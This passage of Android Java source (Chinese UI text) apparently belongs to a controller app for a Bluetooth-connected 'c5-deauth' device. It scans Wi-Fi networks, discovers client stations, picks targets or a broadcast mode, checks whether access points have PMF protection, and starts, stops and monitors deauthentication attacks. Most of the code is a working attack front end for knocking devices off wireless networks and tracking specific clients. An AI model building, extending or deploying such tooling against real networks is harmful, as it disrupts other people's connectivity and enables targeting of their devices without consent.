                    new AlertDialog.Builder(this)
                            .setTitle("RSN / PMF 检查")
                            .setMessage(msg)
                            .setPositiveButton("知道了", null)
                            .show();
                    log((pmf ? "⚠ PMF 开启：" : "PMF 关闭：") + a.mac, pmf ? cWarn : cOk);
                });
            } catch (Exception e) {
                ui.post(() -> toast("检查失败：" + e.getMessage()));
            }
        });
    }

    private void refreshButtons() {
        if (btnStart == null) return;
        boolean idle = connected && !running;
        boolean ready = idle && (targetSet || bcast) && !bssids.isEmpty();
        btnStart.setEnabled(idle);
        btnStop.setEnabled(connected && running);
        btnStart.setAlpha(ready ? 1f : (idle ? 0.6f : 0.45f));
        btnStop.setAlpha(connected && running ? 1f : 0.45f);
        btnConnect.setEnabled(!connected);
        btnConnect.setText(connected ? "已连接" : "连接设备");
        if (connected) {
            btnConnect.setBackground(round(cCardIn, 16, cLine));
            btnConnect.setTextColor(cDim);
        } else {
            btnConnect.setBackground(round(cAccent, 16, 0));
            btnConnect.setTextColor(themeMode == 1 ? 0xFFFFFFFF : 0xFF04241F);
        }
        tvConn.setText((connected ? "● " : "○ ") + connTxt);
        tvConn.setTextColor(connected ? cOk : cDim);
        if (tvAtkHint != null) {
            if (!idle) {
                tvAtkHint.setVisibility(View.GONE);
            } else if (!targetSet && !bcast) {
                tvAtkHint.setText("还缺：目标 MAC，或打开广播模式");
                tvAtkHint.setTextColor(cWarn);
                tvAtkHint.setVisibility(View.VISIBLE);
            } else if (bssids.isEmpty()) {
                tvAtkHint.setText("还缺：至少一个 BSSID（扫描页添加）");
                tvAtkHint.setTextColor(cWarn);
                tvAtkHint.setVisibility(View.VISIBLE);
            } else if (allSta && matchedClients == 0) {
                tvAtkHint.setText("提示：先做一次客户端发现，定向模式才有目标（广播仍生效）");
                tvAtkHint.setTextColor(cDim);
                tvAtkHint.setVisibility(View.VISIBLE);
            } else {
                tvAtkHint.setText("就绪，可以开始");
                tvAtkHint.setTextColor(cOk);
                tvAtkHint.setVisibility(View.VISIBLE);
            }
        }
    }

    // ================================================================ BLE

    private boolean hasPerms() {
        if (Build.VERSION.SDK_INT >= 31) {
            return checkSelfPermission(Manifest.permission.BLUETOOTH_SCAN) == PackageManager.PERMISSION_GRANTED
                    && checkSelfPermission(Manifest.permission.BLUETOOTH_CONNECT) == PackageManager.PERMISSION_GRANTED;
        }
        return checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED;
    }

    private void ensurePerms() {
        if (hasPerms()) {
            requestNotifPerm();
            return;
        }
        if (Build.VERSION.SDK_INT >= 31) {
            requestPermissions(new String[]{
                    Manifest.permission.BLUETOOTH_SCAN, Manifest.permission.BLUETOOTH_CONNECT}, REQ_PERM);
        } else {
            requestPermissions(new String[]{Manifest.permission.ACCESS_FINE_LOCATION}, REQ_PERM);
        }
        requestNotifPerm();
    }

    private void requestNotifPerm() {
        if (Build.VERSION.SDK_INT >= 33
                && checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
            try {
                requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, 1003);
            } catch (Throwable ignored) {}
        }
    }

    private void startKeepAlive() {
        try {
            Intent i = new Intent(this, KeepAliveService.class);
            if (Build.VERSION.SDK_INT >= 26) {
                startForegroundService(i);
            } else {
                startService(i);
            }
        } catch (Throwable ignored) {}
    }

    private void stopKeepAlive() {
        try {
            stopService(new Intent(this, KeepAliveService.class));
        } catch (Throwable ignored) {}
    }

    @Override
    public void onRequestPermissionsResult(int req, String[] p, int[] g) {
        super.onRequestPermissionsResult(req, p, g);
        if (req == 1002) {
            if (hasWifiPerm()) {
                if (pendingPhoneScan) {
                    pendingPhoneScan = false;
                    phoneScan();
                }
            } else {
                pendingPhoneScan = false;
                toast("缺少权限：附近的设备 / 位置");
                new AlertDialog.Builder(this)
                        .setTitle("缺少 Wi-Fi 扫描权限")
                        .setMessage("请在系统设置中允许“附近的设备”和“位置”权限。")
                        .setPositiveButton("去设置", (d, w) -> openAppSettings())
                        .setNegativeButton("取消", null)
                        .show();
            }
            return;
        }
        if (req == REQ_PERM && !hasPerms()) {
            toast("需要蓝牙权限才能扫描设备");
            new AlertDialog.Builder(this)
                    .setTitle("缺少蓝牙权限")
                    .setMessage("请在系统设置中允许“附近的设备”权限，否则无法连接设备。")
                    .setPositiveButton("去设置", (d, w) -> {
                        Intent i = new Intent(android.provider.Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                                Uri.fromParts("package", getPackageName(), null));
                        startActivity(i);
                    })
                    .setNegativeButton("取消", null)
                    .show();
        }
    }

    private void connectClick() {
        if (adapter == null) { toast("此设备没有蓝牙"); return; }
        if (!hasPerms()) { ensurePerms(); return; }
        if (!adapter.isEnabled()) {
            startActivityForResult(new Intent(BluetoothAdapter.ACTION_REQUEST_ENABLE), 2001);
            return;
        }
        if (scanning) return;
        scanner = adapter.getBluetoothLeScanner();
        if (scanner == null) { toast("扫描不可用"); return; }
        connTxt = "搜索中…";
        refreshButtons();
        List<ScanFilter> filters = new ArrayList<>();
        ScanSettings settings = new ScanSettings.Builder()
                .setScanMode(ScanSettings.SCAN_MODE_LOW_LATENCY).build();
        scanner.startScan(filters, settings, scanCb);
        scanning = true;
        ui.postDelayed(() -> {
            if (scanning && !connected) {
                stopScan();
                connTxt = "未找到设备";
                refreshButtons();
                toast("没找到 c5-deauth，请确认设备已上电");
            }
        }, 12000);
    }

    private final ScanCallback scanCb = new ScanCallback() {
        @Override
        public void onScanResult(int type, ScanResult result) {
            BluetoothDevice d = result.getDevice();
            String name = null;
            try { name = d.getName(); } catch (SecurityException ignored) {}
            boolean match = name != null && name.contains("c5-deauth");
            if (!match) {
                try {
                    List<android.os.ParcelUuid> us =
                            result.getScanRecord() != null ? result.getScanRecord().getServiceUuids() : null;
                    if (us != null) {
                        for (android.os.ParcelUuid u : us) {
                            if (SVC.equals(u.getUuid())) { match = true; break; }
                        }
                    }
                } catch (Exception ignored) {}
            }
            if (!match) return;
            stopScan();
            connTxt = "连接中…";
            refreshButtons();
            if (Build.VERSION.SDK_INT >= 23) {
                gatt = d.connectGatt(MainActivity.this, false, gattCb, BluetoothDevice.TRANSPORT_LE);
            } else {
                gatt = d.connectGatt(MainActivity.this, false, gattCb);
            }
        }
        @Override
        public void onScanFailed(int error) {
            scanning = false;
            connTxt = "扫描失败 " + error;
            refreshButtons();
        }
    };

    private void stopScan() {
        scanning = false;
        try { if (scanner != null) scanner.stopScan(scanCb); } catch (Exception ignored) {}
    }

    private final BluetoothGattCallback gattCb = new BluetoothGattCallback() {
        @Override
        public void onConnectionStateChange(BluetoothGatt g, int status, int newState) {
            if (newState == BluetoothProfile.STATE_CONNECTED) {
                servicesRequested = false;
                try { g.requestMtu(517); } catch (Exception ignored) {}
                // Some stacks never report the MTU change; do not stall on it.
                ui.postDelayed(() -> {
                    if (!servicesRequested && gatt != null) {
                        servicesRequested = true;
                        try { gatt.discoverServices(); } catch (Exception ignored) {}
                    }
                }, 1200);
            } else if (newState == BluetoothProfile.STATE_DISCONNECTED) {
                connected = false;
                subscribed = false;
                servicesRequested = false;
                gotData = false;
                stopKeepAlive();
                ui.post(() -> {
                    connTxt = "已断开";
                    refreshButtons();
                    log("连接断开", cWarn);
                });
            }
        }

        @Override
        public void onMtuChanged(BluetoothGatt g, int mtu, int status) {
            if (servicesRequested) return;
            servicesRequested = true;
            try { g.discoverServices(); } catch (Exception ignored) {}
        }

        @Override
        public void onServicesDiscovered(BluetoothGatt g, int status) {
            if (status != BluetoothGatt.GATT_SUCCESS) {
                ui.post(() -> { connTxt = "服务发现失败"; refreshButtons(); });
                return;
            }
            BluetoothGattService s = g.getService(SVC);
            if (s == null) { ui.post(() -> { connTxt = "无控制服务"; refreshButtons(); }); return; }
            chRx = s.getCharacteristic(CH_RX);
            chTx = s.getCharacteristic(CH_TX);
            if (chRx == null || chTx == null) {
                ui.post(() -> { connTxt = "服务不完整"; refreshButtons(); });
                return;
            }
            try {
                g.setCharacteristicNotification(chTx, true);
                BluetoothGattDescriptor d = chTx.getDescriptor(CCCD);
                if (d == null) {
                    ui.post(() -> { connTxt = "缺少通知描述符"; refreshButtons(); });
                    return;
                }
                boolean ok;
                if (Build.VERSION.SDK_INT >= 33) {
                    ok = g.writeDescriptor(d, BluetoothGattDescriptor.ENABLE_NOTIFICATION_VALUE)
                            == android.bluetooth.BluetoothStatusCodes.SUCCESS;
                } else {
                    d.setValue(BluetoothGattDescriptor.ENABLE_NOTIFICATION_VALUE);
                    ok = g.writeDescriptor(d);
                }
                if (!ok) {
                    ui.post(() -> { connTxt = "通知订阅请求失败"; refreshButtons(); });
                } else {
                    ui.postDelayed(() -> {
                        if (!subscribed) {
                            connTxt = "订阅通知无响应，请断开重连";
                            refreshButtons();
                            log("3 秒内未收到订阅回调", cDanger);
                        }
                    }, 3000);
                }
            } catch (Exception e) {
                ui.post(() -> { connTxt = "通知订阅异常"; refreshButtons(); });
            }
        }

        @Override
        public void onDescriptorWrite(BluetoothGatt g, BluetoothGattDescriptor d, int status) {
            if (!CCCD.equals(d.getUuid())) return;
            subscribed = status == BluetoothGatt.GATT_SUCCESS;
            ui.post(() -> {
                if (subscribed) {
                    connected = true;
                    connTxt = "已连接";
                    startKeepAlive();
                    bssids.clear();
                    bssidSig = "";
                    stas.clear();
                    aps.clear();
                    bsExpected = 0;
                    log("通知已订阅", cOk);
                    refreshButtons();
                    render();
                    renderStations();
                    renderAps();
                    refresh();
                } else {
                    connTxt = "通知订阅失败(" + status + ")";
                    log("通知订阅失败 status=" + status, cDanger);
                    refreshButtons();
                }
            });
        }

        @Override
        public void onCharacteristicChanged(BluetoothGatt g, BluetoothGattCharacteristic c) {
            if (Build.VERSION.SDK_INT < 33) chunk(c.getValue());
        }

        @Override
        public void onCharacteristicChanged(BluetoothGatt g, BluetoothGattCharacteristic c, byte[] value) {
            chunk(value);
        }
    };

    private final Map<Integer, List<JSONObject>> apStream = new HashMap<>();

    private boolean gotData = false;
    private boolean pendingPhoneScan = false;

    private void chunk(byte[] data) {
        if (data == null) return;
        if (!gotData) {
            gotData = true;
            final int n = data.length;
            ui.post(() -> log("已收到设备数据（通知链路正常，" + n + " 字节）", cOk));
        }
        synchronized (buf) {
            buf.append(new String(data, StandardCharsets.UTF_8));
            int i;
            while ((i = buf.indexOf("\n")) >= 0) {
                String line = buf.substring(0, i).trim();
                buf.delete(0, i + 1);
                if (line.isEmpty()) continue;
                JSONObject o;
                try { o = new JSONObject(line); } catch (Exception e) { continue; }
                if (o.has("ev")) {
                    handleEvent(o);
                    continue;
                }
                int id = o.optInt("id", -1);
                if (id < 0) continue;
                if (o.has("ap")) {
                    // streamed scan result: one AP per line
                    int found;
                    synchronized (apStream) {
                        List<JSONObject> list = apStream.get(id);
                        if (list == null) {
                            list = new ArrayList<>();
                            apStream.put(id, list);
                        }
                        list.add(o.optJSONObject("ap"));
                        found = list.size();
                    }
                    final int n = found;
                    ui.post(() -> {
                        if (scanProgress != null && scanProgress.getVisibility() == View.VISIBLE
                                && scanProgress.isIndeterminate() && scanProgressText != null) {
                            scanProgressText.setText("扫描中… 已发现 " + n + " 个");
                        }
                    });
                } else if (o.has("sta")) {
                    synchronized (staStream) {
                        List<JSONObject> list = staStream.get(id);
                        if (list == null) {
                            list = new ArrayList<>();
                            staStream.put(id, list);
                        }
                        list.add(o.optJSONObject("sta"));
                    }
                } else if (o.optInt("done", 0) == 1) {
                    List<JSONObject> stList;
                    synchronized (staStream) {
                        stList = staStream.remove(id);
                    }
                    if (stList != null) {
                        JSONArray arr = new JSONArray();
                        for (JSONObject x : stList) arr.put(x);
                        try { o.put("stas", arr); } catch (Exception ignored) {}
                    } else {
                        List<JSONObject> list;
                        synchronized (apStream) {
                            list = apStream.remove(id);
                        }
                        JSONArray arr = new JSONArray();
                        if (list != null) {
                            for (JSONObject a : list) arr.put(a);
                        }
                        try { o.put("aps", arr); } catch (Exception ignored) {}
                    }
                    synchronized (replies) {
                        replies.put(id, o);
                    }
                } else {
                    synchronized (replies) {
                        replies.put(id, o);
                    }
                }
            }
        }
    }

    private void handleEvent(JSONObject o) {
        String ev = o.optString("ev");
        if ("st".equals(ev)) {
            ui.post(() -> applyTelemetry(o));
            return;
        }
        if ("bs".equals(ev)) {
            final int n = o.optInt("n", 0);
            ui.post(() -> {
                bssids.clear();
                bsExpected = n;
                bssidSig = "";
                render();
            });
            return;
        }
        if ("b".equals(ev)) {
            final String m = o.optString("m");
            final int c = o.optInt("c");
            final String s = o.optString("s", "");
            ui.post(() -> {
                localAddBssid(m, c, s);
                render();
            });
            return;
        }
        if ("deauth".equals(ev)) {
            final String src = o.optString("src");
            final String dst = o.optString("dst");
            final int ct = o.optInt("ct", 0);
            final int ch = o.optInt("ch", 0);
            final int rs = o.optInt("rs", 0);
            ui.post(() -> {
                detectTotal += ct;
                long now2 = System.currentTimeMillis();
                if (detLastT == 0) {
                    detLastT = now2;
                    detLastTotal = detectTotal;
                } else if (now2 - detLastT >= 800) {
                    detRate = (detectTotal - detLastTotal) * 1000 / Math.max(1, now2 - detLastT);
                    detLastTotal = detectTotal;
                    detLastT = now2;
                }
                if (tvDetect != null) {
                    tvDetect.setText("累计 " + detectTotal + " 帧 · " + detRate + " 帧/s");
                }
                log("deauth 源 " + src + " → " + dst + " ×" + ct + " ch" + ch + " rs" + rs, cDanger);
            });
            return;
        }
        if ("warn".equals(ev)) {
            final String m = o.optString("msg", "设备告警");
            ui.post(() -> {
                toast(m);
                log(m, cDanger);
            });
            return;
        }
        if ("scan".equals(ev)) {
            String phase = o.optString("phase");
            ui.post(() -> {
                if ("begin".equals(phase)) toast("设备开始扫描…");
            });
        } else if ("watch".equals(ev)) {
            String bssid = o.optString("bssid");
            int ch = o.optInt("ch");
            int rssi = o.optInt("rssi");
            ui.post(() -> {
                watchTxt = "监控中：" + bssid + "  ch" + ch + "  " + rssi + " dBm";
                if (tvWatch != null) tvWatch.setText(watchTxt);
                log("监控 → " + bssid + " ch" + ch + " " + rssi + "dBm", cAccent);
            });
        }
    }

    private boolean write(String s) {
        if (!connected || gatt == null || chRx == null) return false;
        byte[] b = s.getBytes(StandardCharsets.UTF_8);
        for (int attempt = 0; attempt < 3; attempt++) {
            try {
                boolean ok;
                if (Build.VERSION.SDK_INT >= 33) {
                    ok = gatt.writeCharacteristic(chRx, b,
                            BluetoothGattCharacteristic.WRITE_TYPE_NO_RESPONSE)
                            == android.bluetooth.BluetoothStatusCodes.SUCCESS;
                } else {
                    chRx.setWriteType(BluetoothGattCharacteristic.WRITE_TYPE_NO_RESPONSE);
                    chRx.setValue(b);
                    ok = gatt.writeCharacteristic(chRx);
                }
                if (ok) return true;
            } catch (Exception ignored) {}
            try { Thread.sleep(35); } catch (InterruptedException ignored) {}
        }
        return false;
    }

    /** Send "@id cmd" and wait for the reply carrying that id. */
    private JSONObject req(String cmd, long timeoutMs) throws Exception {
        if (!connected) throw new Exception("未连接");
        int id;
        synchronized (replies) {
            id = nextId++;
            replies.remove(id);
        }
        reqBusy = true;
        try {
            if (!write("@" + id + " " + cmd + "\n")) {
                throw new Exception("写入失败");
            }
            long end = System.currentTimeMillis() + timeoutMs;
            while (System.currentTimeMillis() < end) {
                synchronized (replies) {
                    JSONObject r = replies.remove(id);
                    if (r != null) return r;
                }
                Thread.sleep(30);
            }
            throw new Exception("超时");
        } finally {
            reqBusy = false;
        }
    }

    /** Add a BSSID (with its SSID) and reflect it in the UI immediately. */
    private void addBssid(String mac, int ch, String ssid, String okMsg) {
        final String line = "bssid " + mac + " " + ch
                + (ssid != null && !ssid.isEmpty() ? " " + ssid : "");
        io.execute(() -> {
            try {
                JSONObject r = req(line, 8000);
                boolean ok = r.optBoolean("ok");
                String err = r.optString("err", "加入失败");
                ui.post(() -> {
                    if (ok) {
                        localAddBssid(mac, ch, ssid);
                        render();
                        toast(okMsg);
                        refresh();
                    } else {
                        toast(err);
                    }
                });
            } catch (Exception e) {
                ui.post(() -> toast("加入失败：" + e.getMessage()));
            }
        });
    }

    private void localAddBssid(String mac, int ch, String ssid) {
        for (String[] b : bssids) {
            if (b[0].equalsIgnoreCase(mac)) {
                b[1] = String.valueOf(ch);
                if (ssid != null && !ssid.isEmpty()) {
                    b[2] = ssid;
                }
                return;
            }
        }
        bssids.add(new String[]{mac, String.valueOf(ch), ssid == null ? "" : ssid});
    }

    private void cmd(String line, String okMsg) {
        cmd(line, okMsg, null);
    }

    private void cmd(String line, String okMsg, Runnable onOk) {
        io.execute(() -> {
            try {
                JSONObject r = req(line, 10000);
                if (r.optBoolean("ok")) {
                    ui.post(() -> {
                        toast(okMsg);
                        if (onOk != null) onOk.run();
                        refresh();
                    });
                } else {
                    String err = r.optString("err", "失败");
                    ui.post(() -> toast(err));
                }
            } catch (Exception e) {
                ui.post(() -> toast("操作失败：" + e.getMessage()));
            }
        });
    }

    private void startAttack() {
        if (!connected) {
            toast("请先连接设备");
            return;
        }
        String t = etTarget.getText().toString().trim();
        if (t.isEmpty() && !targetSet && !bcast) {
            toast("还缺目标：设置 MAC，或打开「广播模式」");
            selectTab(0);
            return;
        }
        if (bssids.isEmpty()) {
            toast("还缺 BSSID：去「扫描」页点 AP 添加");
            selectTab(1);
            return;
        }
        String d = etDuration == null ? "" : etDuration.getText().toString().trim();
        String line = d.isEmpty() ? "start" : "start " + d;
        cmd(line, "已启动");
    }

    private void toggleWatch() {
        if (watchOn) {
            cmd("watch stop", "已停止监控");
            watchOn = false;
            watchTxt = "未监控";
            return;
        }
        String t = etTarget.getText().toString().trim();
        if (t.isEmpty()) { toast("先在目标栏填 MAC"); return; }
        toast("开始监控 " + t);
        io.execute(() -> {
            try {
                JSONObject r = req("watch " + t, 8000);
                if (r.optBoolean("ok")) {
                    watchOn = true;
                    watchTxt = "监控中，等待目标出现…";
                    ui.post(() -> { render(); toast("监控已开启"); });
                } else {
                    ui.post(() -> toast(r.optString("err", "无法开启")));
                }
            } catch (Exception e) {
                ui.post(() -> toast("开启失败：" + e.getMessage()));
            }
        });
    }

    private void doFindsta() {
        String t = etTarget.getText().toString().trim();
        if (t.isEmpty()) { toast("先在目标栏填 MAC"); return; }
        toast("正在定位 " + t + "…");
        io.execute(() -> {
            try {
                JSONObject r = req("findsta " + t, 15000);
                ui.post(() -> {
                    if (r.optBoolean("ok")) {
                        String b = r.optString("bssid");
                        int ch = r.optInt("ch");
                        toast("在 " + b + " ch" + ch);
                        log("定位 " + t + " → " + b + " ch" + ch, cOk);
                    } else {
                        toast(r.optString("err", "没找到"));
                    }
                });
            } catch (Exception e) {
                ui.post(() -> toast("定位失败：" + e.getMessage()));
            }
        });
    }

    private boolean hasWifiPerm() {
        boolean fine = checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION)
                == PackageManager.PERMISSION_GRANTED;
        if (Build.VERSION.SDK_INT >= 33) {
            boolean nearby = checkSelfPermission(Manifest.permission.NEARBY_WIFI_DEVICES)
                    == PackageManager.PERMISSION_GRANTED;
            return nearby && fine;
        }
        return fine;
    }

    private void requestWifiPerm() {
        if (Build.VERSION.SDK_INT >= 33) {
            requestPermissions(new String[]{
                    Manifest.permission.NEARBY_WIFI_DEVICES,
                    Manifest.permission.ACCESS_FINE_LOCATION}, 1002);
        } else {
            requestPermissions(new String[]{Manifest.permission.ACCESS_FINE_LOCATION}, 1002);
        }
    }

    private boolean locationEnabled() {
        try {
            android.location.LocationManager lm = (android.location.LocationManager)
                    getSystemService(Context.LOCATION_SERVICE);
            return lm != null && lm.isProviderEnabled(android.location.LocationManager.GPS_PROVIDER);
        } catch (Throwable t) {
            return true;
        }
    }

    private void openAppSettings() {
        try {
            startActivity(new Intent(android.provider.Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                    Uri.fromParts("package", getPackageName(), null)));
        } catch (Throwable ignored) {}
    }

    /** Phone-side scan: the device only has to confirm the chosen BSSID. */
    private void phoneScan() {
        if (!hasWifiPerm()) {
            pendingPhoneScan = true;
            requestWifiPerm();
            return;
        }
        if (!locationEnabled()) {
            new AlertDialog.Builder(this)
                    .setTitle("需要开启定位服务")
                    .setMessage("Android 要求定位服务处于开启状态，才能读取 Wi-Fi 扫描结果（即使已授予“附近的设备”权限）。")
                    .setPositiveButton("去开启", (d, w) -> {
                        try {
                            startActivity(new Intent(
                                    android.provider.Settings.ACTION_LOCATION_SOURCE_SETTINGS));
                        } catch (Throwable ignored) {}
                    })
                    .setNegativeButton("取消", null)
                    .show();
            return;
        }
        android.net.wifi.WifiManager wm = (android.net.wifi.WifiManager)
                getApplicationContext().getSystemService(Context.WIFI_SERVICE);
        if (wm == null) {
            toast("无法访问手机 Wi-Fi");
            return;
        }
        try {
            if (!wm.isWifiEnabled()) {
                toast("请先打开手机 Wi-Fi");
                return;
            }
        } catch (Throwable ignored) {}
        toast("手机扫描中…");
        try {
            boolean started = wm.startScan();
            log("手机 startScan=" + started, cDim);
        } catch (Throwable t) {
            log("手机 startScan 异常：" + t.getMessage(), cWarn);
        }
        ui.postDelayed(() -> collectPhoneScan(wm, 0), 2000);
    }

    private void collectPhoneScan(android.net.wifi.WifiManager wm, int attempt) {
        List<android.net.wifi.ScanResult> rs = null;
        try {
            rs = wm.getScanResults();
        } catch (Throwable t) {
            toast("系统拒绝返回扫描结果：" + t.getMessage());
            return;
        }
        if ((rs == null || rs.isEmpty()) && attempt < 2) {
            log("扫描结果为空，重试 " + (attempt + 1), cWarn);
            ui.postDelayed(() -> collectPhoneScan(wm, attempt + 1), 1600);
            return;
        }
        phoneAps.clear();
        if (rs != null) {
            for (android.net.wifi.ScanResult r : rs) {
                Ap a = new Ap();
                a.ssid = r.SSID == null ? "" : r.SSID;
                a.mac = r.BSSID;
                int f = r.frequency;
                a.ch = f == 2484 ? 14 : (f >= 2412 && f <= 2472)
                        ? (f - 2407) / 5 : (f - 5000) / 5;
                a.rssi = r.level;
                String cap = r.capabilities == null ? "" : r.capabilities;
                a.auth = cap.contains("WPA3") ? "WPA3"
                        : cap.contains("WPA2") ? "WPA2"
                        : cap.contains("WPA") ? "WPA"
                        : cap.contains("WEP") ? "WEP" : "OPEN";
                phoneAps.add(a);
            }
        }
        Collections.sort(phoneAps, (x, y) -> Integer.compare(y.rssi, x.rssi));
        renderPhoneAps();
        if (phoneAps.isEmpty()) {
            log("未扫到 Wi-Fi：请检查定位服务与 Wi-Fi 开关", cWarn);
        }
        toast("手机扫到 " + phoneAps.size() + " 个");
    }

    private void renderPhoneAps() {
        if (phoneList == null) return;
        phoneList.removeAllViews();
        if (phoneAps.isEmpty()) {
            phoneList.addView(text("还没有结果", 11.5f, cDim, false));
            return;
        }
        Map<String, List<Ap>> groups = new LinkedHashMap<>();
        for (Ap a : phoneAps) {
            String key = a.ssid == null ? "" : a.ssid;
            List<Ap> l = groups.get(key);
            if (l == null) {
                l = new ArrayList<>();
                groups.put(key, l);
            }
            l.add(a);
        }
        for (Map.Entry<String, List<Ap>> e : groups.entrySet()) {
            final String ssid = e.getKey();
            final List<Ap> list = e.getValue();
            if (list.size() > 1) {
                LinearLayout h = row();
                TextView name = text((ssid.isEmpty() ? "(隐藏)" : ssid) + "  ×" + list.size(),
                        13, cTxt, true);
                name.setSingleLine(true);
                h.addView(name, new LinearLayout.LayoutParams(0,
                        ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
                Button all = button("全部加入", 1);
                all.setMinHeight(dp(34));
                all.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
                all.setOnClickListener(v -> addGroupToDevice(list));
                h.addView(all);
                phoneList.addView(h);
            }
            for (Ap a : list) {
                LinearLayout r = row();
                LinearLayout left = new LinearLayout(this);
                left.setOrientation(LinearLayout.VERTICAL);
                if (list.size() == 1) {
                    left.addView(text(a.ssid == null || a.ssid.isEmpty() ? "(隐藏)" : a.ssid,
                            13, cTxt, true));
                }
                left.addView(mono(a.mac + "  ch" + a.ch + "  " + a.auth + "  " + a.rssi + "dBm",
                        10, cDim));
                r.addView(left, new LinearLayout.LayoutParams(0,
                        ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
                Button send = button("→设备", 1);
                send.setMinHeight(dp(34));
                send.setMinWidth(dp(64));
                send.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
                send.setOnClickListener(v -> sendToDevice(a));
                r.addView(send);
                phoneList.addView(r);
            }
        }
    }

    /** Add every BSSID of one SSID (e.g. 2.4G + 5G) in one tap. */
    private void addGroupToDevice(List<Ap> group) {
        toast("正在加入 " + group.size() + " 个 BSSID…");
        io.execute(() -> {
            int ok = 0;
            for (Ap a : group) {
                try {
                    JSONObject r = req("bssid " + a.mac + " " + a.ch
                            + (a.ssid == null || a.ssid.isEmpty() ? "" : " " + a.ssid), 6000);
                    if (r.optBoolean("ok")) {
                        ok++;
                        final Ap x = a;
                        ui.post(() -> localAddBssid(x.mac, x.ch, x.ssid));
                    }
                    Thread.sleep(50);
                } catch (Exception ignored) {}
            }
            final int done = ok;
            ui.post(() -> {
                render();
                toast("已加入 " + done + " 个 BSSID");
                refresh();
            });
        });
    }

    private void sendToDevice(Ap a) {
        if (running) { toast("请先停止攻击"); return; }
        toast("正在让设备确认该 AP…");
        io.execute(() -> {
            try {
                JSONObject v = req("verify " + a.mac + " " + a.ch, 25000);
                boolean found = v.optBoolean("ok") && v.optInt("found", 0) == 1;
                if (!found) {
                    ui.post(() -> toast("设备没扫到该 AP（可能太远）"));
                    return;
                }
                JSONObject r = req("bssid " + a.mac + " " + a.ch
                        + (a.ssid != null && !a.ssid.isEmpty() ? " " + a.ssid : ""), 6000);
                boolean ok = r.optBoolean("ok");
                String err = r.optString("err", "加入失败");
                ui.post(() -> {
                    if (ok) {
                        localAddBssid(a.mac, a.ch, a.ssid);
                        render();
                        toast("设备已验证并加入：" + a.mac);
                        refresh();
                    } else {
                        toast(err);
                    }
                });
            } catch (Exception e) {
                ui.post(() -> toast("失败：" + e.getMessage()));
            }
        });
    }

    /** Passive station discovery: device sweeps channels for 6 s. */
    private void doStations(final int ch) {
        if (!connected) { toast("请先连接设备"); return; }
        if (running) { toast("请先停止攻击再发现客户端"); return; }
        if (scanBusy) return;
        scanBusy = true;
        startTimedProgress(12000, "监听客户端");
        toast(ch > 0 ? ("正在监听 ch" + ch + " 的客户端（约 12 秒）…")
                : "正在监听全部信道客户端（约 12 秒）…");
        io.execute(() -> {
            try {
                JSONObject r = req(ch > 0 ? ("stations " + ch) : "stations", 30000);
                JSONArray arr = r.optJSONArray("stas");
                List<Sta> list = new ArrayList<>();
                if (arr != null) {
                    for (int i = 0; i < arr.length(); i++) {
                        JSONObject o = arr.getJSONObject(i);
                        Sta s = new Sta();
                        s.mac = o.optString("mac");
                        s.bssid = o.optString("bssid");
                        s.ch = o.optInt("ch");
                        s.rssi = o.optInt("rssi");
                        s.ssid = o.optString("s", "");
                        if (s.ssid.isEmpty()) {
                            for (Ap a : aps) {
                                if (a.mac.equalsIgnoreCase(s.bssid)) {
                                    s.ssid = a.ssid == null ? "" : a.ssid;
                                    break;
                                }
                            }
                        }
                        list.add(s);
                    }
                }
                ui.post(() -> {
                    stas.clear();
                    stas.addAll(list);
                    renderStations();
                    log("客户端发现：" + list.size() + " 个", cOk);
                    toast("发现 " + list.size() + " 个客户端");
                });
            } catch (Exception e) {
                ui.post(() -> toast("发现失败：" + e.getMessage()));
            } finally {
                scanBusy = false;
                ui.post(() -> {
                    stopTimedProgress();
                    hideProgress();
                });
            }
        });
    }

    private void renderStations() {
        if (staList == null) return;
        staList.removeAllViews();
        if (stas.isEmpty()) {
            staList.addView(text("还没有结果", 11.5f, cDim, false));
            return;
        }
        for (Sta s : stas) {
            LinearLayout row = row();
            LinearLayout left = new LinearLayout(this);
            left.setOrientation(LinearLayout.VERTICAL);
            String name = s.ssid == null || s.ssid.isEmpty() ? "(未知 SSID)" : s.ssid;
            TextView nm = text(name, 13, cTxt, true);
            nm.setSingleLine(true);
            nm.setEllipsize(TextUtils.TruncateAt.END);
            left.addView(nm);
            left.addView(mono(s.mac, 11, cDim));
            left.addView(mono("AP " + s.bssid + "  ch" + s.ch + "  " + s.rssi + "dBm",
                    10, cDim));
            row.addView(left, new LinearLayout.LayoutParams(0,
                    ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
            Button use = button("目标", 1);
            use.setMinHeight(dp(34));
            use.setMinWidth(dp(56));
            use.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
            use.setOnClickListener(v -> {
                etTarget.setText(s.mac);
                prefs.edit().putString("target", s.mac).apply();
                cmd("target " + s.mac, "目标已设置", () -> {
                    target = s.mac;
                    targetSet = true;
                    render();
                });
            });
            row.addView(use);
            staList.addView(row);
        }
    }

    private void pickChannel() {
        final int[] chans = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13,
                36, 40, 44, 48, 52, 56, 60, 64, 149, 153, 157, 161, 165};
        String[] labels = new String[chans.length];
        for (int i = 0; i < chans.length; i++) {
            labels[i] = (chans[i] <= 14 ? "2.4G  ch " : "5G    ch ") + chans[i];
        }
        new AlertDialog.Builder(this)
                .setTitle("当前信道 " + curCh)
                .setItems(labels, (d, i) -> cmd("ch " + chans[i], "信道已切换", () -> {
                    curCh = chans[i];
                    if (btnChannel != null) btnChannel.setText("信道 " + curCh);
                }))
                .show();
    }

    private void doScan(boolean full) {
        if (!connected) { toast("请先连接设备"); return; }
        if (running) { toast("请先停止攻击再扫描"); return; }
        if (scanBusy) return;
        scanBusy = true;
        toast(full ? "全信道扫描中…" : "扫描中…");
        showProgress(true, full ? "全信道扫描中…" : "扫描中…");
        io.execute(() -> {
            try {
                JSONObject r = req(full ? "scan full" : "scan", full ? 45000 : 22000);
